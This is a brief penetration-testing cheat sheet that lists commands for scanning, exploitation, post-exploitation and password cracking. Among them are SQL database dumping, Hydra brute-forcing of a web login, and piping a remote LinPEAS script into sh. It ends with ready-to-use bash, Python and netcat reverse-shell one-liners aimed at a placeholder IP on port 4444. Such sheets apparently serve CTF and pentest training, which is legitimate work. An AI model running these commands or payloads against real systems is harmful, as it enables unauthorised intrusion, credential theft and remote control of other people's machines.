# 🛠️ Cheat Sheet — Tools

## Scanning
| Tool | Command |
|------|---------|
| **Nmap** | `nmap -sV -A target` |
| **Nikto** | `nikto -h http://target` |
| **Gobuster** | `gobuster dir -u http://target -w wordlist.txt` |
| **Nuclei** | `nuclei -u http://target` |

## Exploitation
| Tool | Command |
|------|---------|
| **SQLMap** | `sqlmap -u "URL" --dump` |
| **Hydra** | `hydra -l admin -P wordlist.txt target http-get-form` |
| **Metasploit** | `msfconsole` → `use exploit/...` |

## Post-Exploitation
| Tool | Command |
|------|---------|
| **LinPEAS** | `curl -L https://.../linpeas.sh \| sh` |
| **John** | `john --wordlist=rockyou.txt hash.txt` |
| **Hashcat** | `hashcat -m 0 hash.txt rockyou.txt` |

## Reverse Shells
```bash
# Bash
bash -i >& /dev/tcp/IP/4444 0>&1

# Python
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Netcat
nc -e /bin/sh IP 4444
```
